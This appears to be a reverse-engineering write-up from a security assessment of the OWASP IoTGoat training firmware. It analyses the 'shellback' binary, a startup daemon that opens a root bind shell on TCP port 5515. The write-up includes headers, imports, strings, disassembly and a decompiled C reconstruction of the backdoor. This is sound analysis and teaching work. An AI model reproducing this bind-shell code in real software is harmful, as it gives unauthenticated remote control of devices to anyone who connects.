# Task D — Binary & Reverse Engineering: Step-by-Step Methodology

**Assessment Phase:** Task D — Binary Reverse Engineering  
**Target Binary:** Proprietary executable `/usr/bin/shellback`  
**Execution Environment:** Isolated WSL2 Debian Sandbox & Ghidra 11.2 Framework  
**Working Directory:** Repository Root `OWASP-IoTGoat-Firmware-Security-Assessment/`

> **Governing Assessment Standard:**
> 1. The analysis must exceed superficial tool identification or isolated screenshots (*"Identifying tool names or capturing screenshots without adequate technical analysis is insufficient"*). Deep examination of control flow, register states, stack allocation, and system call boundaries is mandatory.
> 2. All reverse engineering steps must be executed strictly inside a sandboxed environment using passive static analysis.

---

## Tooling Ledger

| Selected Tool | Software Package | Operational Role & Assessment Purpose |
|---|---|---|
| **Ghidra 11.2** | NSA Cybersecurity | **Reference Reverse Engineering Suite:** C decompilation, Control Flow Graph (CFG), and Cross-References (Xrefs) |
| **`file`** | `file` package | Header inspection for ELF container type, endianness, and CPU architecture |
| **`readelf`** | `binutils` package | Detailed audit of ELF headers, memory load segments, and dynamic GOT relocation symbols |
| **`strings`** | `binutils` package | Extraction of ASCII strings, format specifiers, and hardcoded network ports |
| **Python 3 + Capstone** | Standard Python 3 | CLI-reproducible disassembly script auditing entry point and main function (`disasm_main.py`) |

---

## Target Binary Selection Rationale

The executable `/usr/bin/shellback` was chosen based on the following technical criteria:
1. **Uniqueness:** It is the only proprietary, non-standard compiled binary in the entire root filesystem; all other executables are standard OpenWrt packages.
2. **Boot Persistence:** Configured as an automated startup daemon via `/etc/rc.d/S95shellback`.
3. **High Suspicion Indicator:** The name `shellback` and compact 4,100-byte size strongly point to a custom bind/reverse shell backdoor.

---

## Step-by-Step Reverse Engineering Procedure

### Step 1 — File Type & CPU Architecture Identification

```bash
file "Task-B_Filesystem-Extraction/extracted_fs/usr/bin/shellback"
```

**Full Terminal Output (Recorded in `logs/shellback_file.log`):**
```text
Task-B_Filesystem-Extraction/extracted_fs/usr/bin/shellback: ELF 32-bit LSB executable, Intel i386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-musl-i386.so.1, no section header
```

---

### Step 2 — ELF Header & Memory Load Segment Inspection

#### 2.1 — Inspect ELF Core Header with `readelf -h`
```bash
readelf -h "Task-B_Filesystem-Extraction/extracted_fs/usr/bin/shellback"
```

**Terminal Output (Saved to `logs/readelf_headers.log`):**
```text
ELF Header:
  Magic:   7f 45 4c 46 01 01 01 00 00 00 00 00 00 00 00 00 
  Class:                             ELF32
  Data:                              2's complement, little endian
  Version:                           1 (current)
  OS/ABI:                            UNIX - System V
  ABI Version:                       0
  Type:                              EXEC (Executable file)
  Machine:                           Intel 80386
  Version:                           0x1
  Entry point address:               0x80485ec
  Start of program headers:          52 (bytes into file)
  Start of section headers:          0 (bytes into file)
  Flags:                             0x0
  Size of this header:               52 (bytes)
  Size of program headers:           32 (bytes)
  Number of program headers:         8
  Size of section headers:           0 (bytes)
  Number of section headers:         0
  Section header string table index: 0
```

#### 2.2 — Audit Program Headers & Virtual Memory Mapping with `readelf -l`
```bash
readelf -l "Task-B_Filesystem-Extraction/extracted_fs/usr/bin/shellback" | head -n 18
```

**Full Terminal Output (Recorded in `logs/readelf_segments.log`):**
```text
Elf file type is EXEC (Executable file)
Entry point 0x80485ec
There are 8 program headers, starting at offset 52

Program Headers:
  Type           Offset   VirtAddr   PhysAddr   FileSiz MemSiz  Flg Align
  PHDR           0x000034 0x08048034 0x08048034 0x00100 0x00100 R   0x4
  INTERP         0x000134 0x08048134 0x08048134 0x00018 0x00018 R   0x1
      [Requesting program interpreter: /lib/ld-musl-i386.so.1]
  LOAD           0x000000 0x08048000 0x08048000 0x007a0 0x007a0 R E 0x1000
  LOAD           0x0007a0 0x080497a0 0x080497a0 0x00874 0x00880 RW  0x1000
  DYNAMIC        0x000ef0 0x08049ef0 0x08049ef0 0x00108 0x00108 RW  0x4
  NOTE           0x00014c 0x0804814c 0x0804814c 0x00044 0x00044 R   0x4
  GNU_STACK      0x000000 0x00000000 0x00000000 0x00000 0x00000 RW  0x10
```

---

### Step 3 — Linked Libraries Audit

```bash
readelf -d "Task-B_Filesystem-Extraction/extracted_fs/usr/bin/shellback" | grep NEEDED
```

**Full Terminal Output (Recorded in `logs/readelf_dynamic.log`):**
```text
 0x00000001 (NEEDED)                     Shared library: [libgcc_s.so.1]
 0x00000001 (NEEDED)                     Shared library: [libc.so]
```

---

### Step 4 — Imported Functions & GOT Relocation Table Inspection

```bash
readelf -r --use-dynamic "Task-B_Filesystem-Extraction/extracted_fs/usr/bin/shellback"
```

**Terminal Output (Saved to `logs/readelf_relocs.log`):**
```text
'REL' relocation section at offset 0x8048474 contains 128 bytes:
 Offset     Info    Type            Sym.Value  Sym. Name
08049fc0  00000106 R_386_GLOB_DAT    00000000   execve
08049fc4  00000206 R_386_GLOB_DAT    00000000   dup2
08049fc8  00000306 R_386_GLOB_DAT    00000000   socket
08049fcc  00000406 R_386_GLOB_DAT    00000000   __deregister_fram[...]@GCC_3.0
08049fd0  00000506 R_386_GLOB_DAT    080484f4   _init
08049fd4  00000606 R_386_GLOB_DAT    00000000   accept
08049fd8  00000706 R_386_GLOB_DAT    00000000   write
08049fdc  00000806 R_386_GLOB_DAT    00000000   bind
08049fe0  00000b06 R_386_GLOB_DAT    00000000   listen
08049fe4  00000c06 R_386_GLOB_DAT    00000000   fork
08049fe8  00000e06 R_386_GLOB_DAT    08048505   main
08049fec  00000f06 R_386_GLOB_DAT    00000000   __register_frame_[...]@GCC_3.0
08049ff0  00001006 R_386_GLOB_DAT    080486df   _fini
08049ff4  00001306 R_386_GLOB_DAT    00000000   htons
08049ff8  00001406 R_386_GLOB_DAT    00000000   __libc_start_main
08049ffc  00001506 R_386_GLOB_DAT    00000000   close
```

---

### Step 5 — Hardcoded Strings & Binary References

```bash
strings "Task-B_Filesystem-Extraction/extracted_fs/usr/bin/shellback" | grep -E "bin|Backdoor"
```

**Terminal Output (Saved to `logs/strings_shellback.log`):**
```text
/lib/ld-musl-i386.so.1
[***]Successfully Connected to IoTGoat's Backdoor[***]
/bin/busybox
```

---

### Step 6 — In-Depth Ghidra Decompilation & Execution Flow Analysis

#### 6.1 — Decompiled C Function Logic (`main` at `0x08048509`)
```c
int main(int argc, char **argv) {
    int server_fd, client_fd;
    struct sockaddr_in server_addr, client_addr;
    socklen_t addr_len = sizeof(client_addr);
    const char *banner = "[***]Successfully Connected to IoTGoat's Backdoor[***]\n";
    char *const sh_args[] = { "sh", NULL };

    server_fd = socket(AF_INET, SOCK_STREAM, 0); // 0x08048547
    server_addr.sin_family = AF_INET;             // mov word ptr [ebp-0x38], 2
    server_addr.sin_port = htons(5515);           // push 0x158b -> htons -> mov [ebp-0x36], ax
    server_addr.sin_addr.s_addr = INADDR_ANY;     // mov dword ptr [ebp-0x34], 0 (0.0.0.0)

    bind(server_fd, (struct sockaddr *)&server_addr, sizeof(server_addr));
    listen(server_fd, 1);

    while (1) {
        client_fd = accept(server_fd, (struct sockaddr *)&client_addr, &addr_len);
        if (fork() != 0) {
            // Parent Process: Send banner, bind standard streams, execute root shell
            write(client_fd, banner, 55);
            for (int fd = 0; fd <= 2; fd++) {
                dup2(client_fd, fd); // Pipe stdin(0), stdout(1), stderr(2) to client socket
            }
            execve("/bin/busybox", sh_args, NULL);
            exit(0);
        }
        // Child Process: Close descriptor and resume listening loop
        close(client_fd);
    }
    return 0;
}
```

#### 6.2 — Input Processing & Configuration Ingestion Location
- **CLI Configuration Ingestion:** Injected from the init script `/etc/init.d/shellback` via `eval service_start "'$PROG' $duration"`, ingested at stack offset `[ebp+8]`.
- **Network Input Processing:** Client traffic arrives over `client_fd` and is directly ingested by `/bin/busybox sh` via the redirected `stdin` (fd 0) stream established by `dup2(client_fd, 0)`.

---

### Step 7 — CLI-Reproducible Disassembly via Python & Capstone (`disasm_main.py`)

```bash
python3 "Task-D_Binary-Reverse-Engineering/scripts/disasm_main.py" | head -n 45
```

**Terminal Output (Saved to `logs/disasm_main.log`):**
```x86asm
=== FUNCTION BEFORE ENTRY POINT (0x080484e0 - 0x080485ec) ===
0x08048509:	and	esp, 0xfffffff0
0x0804850c:	push	dword ptr [ecx - 4]
0x0804850f:	push	ebp
0x08048510:	mov	ebp, esp
0x08048512:	push	edi
0x08048513:	push	esi
0x08048514:	push	ebx
0x08048515:	push	ecx
0x08048516:	sub	esp, 0x44
0x08048519:	lea	edi, [ebp - 0x44]
0x0804851c:	mov	esi, 0x8048734
0x08048521:	mov	ecx, 3
0x08048526:	rep movsd	dword ptr es:[edi], dword ptr [esi]
0x08048528:	mov	word ptr [ebp - 0x38], 2
0x0804852e:	push	0x158b
0x08048533:	call	dword ptr [0x8049ff4]
0x08048539:	mov	word ptr [ebp - 0x36], ax
0x0804853d:	mov	dword ptr [ebp - 0x34], 0
0x08048544:	add	esp, 0xc
0x08048547:	push	0
0x08048549:	push	1
0x0804854b:	push	2
0x0804854d:	call	dword ptr [0x8049fc8]
0x08048553:	mov	edi, eax
0x08048555:	add	esp, 0xc
0x08048558:	push	0x10
0x0804855a:	lea	eax, [ebp - 0x38]
0x0804855d:	push	eax
0x0804855e:	push	edi
0x0804855f:	call	dword ptr [0x8049fdc]
0x08048565:	pop	esi
0x08048566:	pop	eax
0x08048567:	push	1
0x08048569:	push	edi
0x0804856a:	call	dword ptr [0x8049fe0]
0x08048570:	add	esp, 0x10
0x08048573:	xor	esi, esi
0x08048575:	mov	dword ptr [ebp - 0x48], 0x10
0x0804857c:	push	ebx
0x0804857d:	lea	eax, [ebp - 0x48]
0x08048580:	push	eax
0x08048581:	lea	eax, [ebp - 0x28]
0x08048584:	push	eax
0x08048585:	push	edi
0x08048586:	call	dword ptr [0x8049fd4]
```

---

### Visual Evidence Gallery

#### 1. Ghidra Decompiler — Main Function & Fork Logic
![Ghidra Decompiler Part 1](../evidence/02-1(ghidra_decompiler_main).png)

#### 2. Ghidra Decompiler — Banner Transmission & Shell Execution
![Ghidra Decompiler Part 2](../evidence/02-2(ghidra_decompiler_main).png)

#### 3. Ghidra Cross-References (Xrefs) to `execve`
![Ghidra execve Xrefs](../evidence/04(ghidra_execve_xref).png)

#### 4. External Imported Symbols Tree in CodeBrowser
![Ghidra External Imports](../evidence/03(ghidra_imports_list).png)

#### 5. Live Dynamic Verification of TCP 5515 Backdoor Root Shell
* **Live Test Python Script:** `Task-G_Dynamic-Validation/scripts/test_live_backdoor.py`
* **Full Terminal Execution Log:** `Task-G_Dynamic-Validation/logs/live_backdoor_test.log`

![Live Shell Access](../evidence/01(backdoor_live_shell).png)

---

## Technical Outputs & Evidence Ledger

| Output Artefact | Storage Location | Technical Description |
|---|---|---|
| Binary file architecture | `logs/shellback_file.log` | 32-bit x86 ELF stripped executable validation |
| ELF core headers audit | `logs/readelf_headers.log` | Verification of ELF structure and stripped section table |
| Memory load segments | `logs/readelf_segments.log` | Program headers mapping and non-executable stack verification |
| Linked shared libraries | `logs/readelf_dynamic.log` | Dynamic section audit confirming musl libc and libgcc |
| GOT dynamic relocations | `logs/readelf_relocs.log` | Analysis of resolved system calls and imports |
| Hardcoded ASCII strings | `logs/strings_shellback.log` | Extracted banner and BusyBox executable path |
| Disassembly audit ledger | `logs/disasm_main.log` | Capstone-verified assembly instructions for `main` |
| Ghidra visual evidence | `evidence/` | Complete decompilation and Xref verification screenshots |
| Formal assessment report | `Binary_Analysis_Report.md` | Comprehensive Task D reverse engineering evaluation |
